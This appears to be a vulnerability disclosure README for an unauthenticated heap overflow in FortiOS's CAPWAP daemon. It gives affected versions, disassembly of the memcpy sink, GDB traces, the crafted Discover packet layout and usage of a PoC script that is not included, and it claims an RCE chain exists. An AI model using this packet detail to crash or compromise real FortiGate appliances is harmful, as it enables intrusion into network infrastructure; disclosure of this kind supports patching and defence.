# FortiOS CAPWAP Out-of-Bounds Write

## Overview

FortiOS's CAPWAP protocol (cw_acd, UDP 5246) parses an attacker-supplied length from crafted control messages and uses it directly as the memcpy size without checking it against the destination buffer or the remaining packet bounds. This causes a pre-auth heap overflow. The issue affects all FortiOS branches where CAPWAP is exposed, not only 8.0.0. Official fixed patch versions have already been released.

An RCE exploit chain has also been demonstrated on multiple VM and hardware appliance variants of FortiOS 8.0.0 and 7.6.8. 

Because heap and segment addresses are highly consistent across hardware appliances, practical exploitation requires no more than 100 times of heap-address guessing to obtain a shell. Further details will be disclosed later.

Due to the refactoring of the CAPWAP protocol parser in newer versions, this vulnerability is no longer exploitable over the public internet and is therefore being disclosed.

| Product | Affected |
|---|---|
| FortiOS 8.0 | <= 8.0.0 |
| FortiOS 7.6 | 7.6.0 through 7.6.8 |
| FortiOS 7.4 | All versions |
| FortiOS 7.2 | All versions |

| Field | Value |
|---|---|
| Impact | Heap Overflow (RCE in specified situation) |
| Attack type | Unauthenticated |
| Service | CAPWAP control, UDP 5246 |

## Workarounds (official)

1. Disable `fabric` allowaccess on all interfaces.

## Root Cause

The overflow lives in the CAPWAP vendor-specific decoder `cw_me_decoder_vsp` (`RVA 0x1B500A0`), the same function that hosted the 2025 CVE (`FF09`/`65289` were removed in this build, **eId 2358** remains).

- eId **2358** handler: `RVA 0x1B59879`
- Sink: `RVA 0x1BAAEE2`

```asm
; word = BE16 @ payload[1:2]  (built byte-by-byte)  -- NO UPPER BOUND (<= 0xFFFF)
0x1BAAECA  lea  0x3(%r14),%rdi    ; dest = meInfo + cursor + 3
0x1BAAED9  mov  %r15,%rdx         ; rdx = word (memcpy size)
0x1BAAEE2  call *0x477dfa8(%rip)  ; memcpy(r14+3, src, word)   <- SINK
```

- The handler reserves only `align8(0xB) = 0x10` bytes for this element.
- `word` is attacker-controlled and unbounded: a single element can `memcpy` up to 0xFFFF bytes.
- `meInfo` = fixed **16 KB slab**; cursor stored as an **absolute pointer** at `meInfo+0x17A0`, write starts at `meInfo+0x17B1`. Redzone `FEEDFACE` at `+0x4000`, next chunk header at `+0x4020`, stride `0x4040`.

### Evidence — IDA (disassembly of the sink, from /bin/init)

```
; 1) the unbounded size word is parsed from the packet and stored at [r14]:
0x1BAAE83  0f b6 47 01        movzbl 0x1(%rdi),%eax      ; BE16 high byte = payload[1]
0x1BAAE87  c1 e0 08           shl    $0x8,%eax
0x1BAAE8A  66 41 89 06        mov    %ax,(%r14)
0x1BAAE8E  0f b6 4f 02        movzbl 0x2(%rdi),%ecx      ; BE16 low byte  = payload[2]
0x1BAAE92  09 c1              or     %eax,%ecx
0x1BAAE94  66 41 89 0e        mov    %cx,(%r14)          ; word stored at [r14]

; 2) cursor (meInfo+0x17A0) is advanced by the unbounded word:
0x1BAAEAA  48 8b 88 a0 17 00 00  mov 0x17a0(%rax),%rcx   ; rcx = cursor
0x1BAAEB1  41 0f b7 16           movzwl (%r14),%edx      ; rdx = word
0x1BAAEB5  48 01 d1              add  %rdx,%rcx          ; cursor += word
0x1BAAEB8  48 83 c1 07           add  $0x7,%rcx
0x1BAAEBC  48 83 e1 f8           and  $0xfffffffffffffff8,%rcx  ; align 8
0x1BAAEC0  48 89 88 a0 17 00 00  mov  %rcx,0x17a0(%rax)  ; meInfo[0x17A0] = cursor

; 3) the sink — memcpy(r14+3, src, word) with NO bound check:
0x1BAAECA  49 8d 7e 03        lea  0x3(%r14),%rdi        ; dest = meInfo + cursor + 3
0x1BAAECE  45 0f b7 3e        movzwl (%r14),%r15d        ; r15 = word
0x1BAAED9  4c 89 fa           mov  %r15,%rdx             ; rdx = word = memcpy size
0x1BAAEE2  ff 15 a8 df 77 04  call *0x477dfa8(%rip)      ; memcpy  <- SINK
0x1BAAEE8  44 29 3d c5 be aa 04  sub %r15d,0x4aabec5(%rip)  ; return = sink+6 == crash frame base+0x1BAAEE8
```

---

Confirmed path on the wire:

```
UDP 5246 -> cwAcProcRawMsg -> cw_me_decode -> cw_me_decoder_vsp (0x1B500A0) -> eId2358 sink (0x1BAAEE2)
```
**GDB dynamic confirmation (this boot, KASLR base = `0x56015e612000`; re-randomized each boot)** — all four breakpoints hit in order while sending an eId2358 packet (`word=0x10`), and the sink fired with `rdx=0x10`:

```
[+] eId2358 handler      @ 0x56016016b879   (RVA 0x1B59879)
[+] SINK memcpy          @ 0x5601601bcee2   (RVA 0x1BAAEE2)  rdx=0x10 <- attacker word
[+] cw_me_decode         @ 0x560160133cb0   (RVA 0x1B21CB0)
[+] cw_me_decoder_vsp    @ 0x5601601620a0   (RVA 0x1B500A0)
[+] eId2358 handler      @ 0x56016016b879   (RVA 0x1B59879)
[+] SINK memcpy          @ 0x5601601bcee2   (RVA 0x1BAAEE2)  rdx=0x10
...
PATH: cw_me_decode -> cw_me_decoder_vsp -> eId2358 handler -> SINK memcpy
```

Packet shape (CAPWAP Control, **Discover**, flag **T=0** plain — no session required):

```
00 10 02 00 00 00 00 00        ; CAPWAP control header
00 00 00 01                    ; Discover message (msg_type=1)
01 <me_len> 00                 ; message element length
...                            ; ME37 (Vendor Specific), OUI 0x00003044, eid=2358
```

ME frame:

```
[type=37:2][len:2][OUI=0x3044:3][eid=2358:2][tag:1][word:2 = BE16]...[payload]
```

---


## PoC Usage

```bash
python exp.py <target_ip> [port]
```

The script's default target is `192.168.182.130:5246`. Check the result on the FortiGate by using following command: 

```
FortiGate-VM64 # diagnose debug crashlog read string cw_acd
3: 2026-12-16 13:44:47 the killed daemon is /bin/cw_acd_helper: status=0x2
15: 2026-12-16 06:07:52 the killed daemon is /bin/cw_acd_helper: status=0x2
18: 2026-12-16 06:16:37 <02805> application cw_acd
37: 2026-12-16 06:16:37 <02805> [0x55fdd7263ee8] => /bin/cw_acd {0x55fdd56b9000}
38: 2026-12-16 06:16:37 <02805> [0x55fdd71dae5e] => /bin/cw_acd {0x55fdd56b9000}
... ...
48: 2026-12-16 06:16:37 <02805> [0x55fdd6b75274] => /bin/cw_acd {0x55fdd56b9000}
51: 2026-12-16 06:16:37 <02805> [0x55fdd6b6c025] => /bin/cw_acd {0x55fdd56b9000}
54: 2026-12-16 06:16:37 Module Violation: process-[cw_acd] pid-[2805] api-[open_w()]
57: 2026-12-16 06:16:37 <02805> application cw_acd
85: 2026-12-16 06:16:37 <02805> [0x55fdd72b9d7a] => /bin/cw_acd {0x55fdd56b9000}
89: 2026-12-16 06:16:37 <02805> [0x55fdd7263ee8] => /bin/cw_acd {0x55fdd56b9000}
... ...
100: 2026-12-16 06:16:37 <02805> [0x55fdd6b75274] => /bin/cw_acd {0x55fdd56b9000}
103: 2026-12-16 06:16:37 <02805> [0x55fdd6b6c025] => /bin/cw_acd {0x55fdd56b9000}
106: 2026-12-16 06:16:37 Module Violation: process-[cw_acd] pid-[2805] api-[open_w()]
108: 2026-12-16 06:16:37 the killed daemon is /bin/cw_acd: status=0x0
109: 2026-12-16 06:16:38 the killed daemon is /bin/cw_acd_helper: status=0x2
111: 2026-12-16 06:16:38 <03963> application cw_acd
130: 2026-12-16 06:16:38 <03963> [0x55fdd7263ee8] => /bin/cw_acd {0x55fdd56b9000}
131: 2026-12-16 06:16:38 <03963> [0x55fdd71dae5e] => /bin/cw_acd {0x55fdd56b9000}
... ...
141: 2026-12-16 06:16:38 <03963> [0x55fdd6b75274] => /bin/cw_acd {0x55fdd56b9000}
144: 2026-12-16 06:16:38 <03963> [0x55fdd6b6c025] => /bin/cw_acd {0x55fdd56b9000}
147: 2026-12-16 06:16:38 Module Violation: process-[cw_acd] pid-[3963] api-[open_w()]
149: 2026-12-16 06:16:38 the killed daemon is /bin/cw_acd: status=0x0
150: 2026-12-16 06:16:40 the killed daemon is /bin/cw_acd_helper: status=0x2
```

A changed `cw_acd` PID or a new `signal 11` / `signal 6` crashlog entry indicates the trigger.

## Security Disclosure

- The local report is dated 2026-07-23.

Found by: pwn_bug
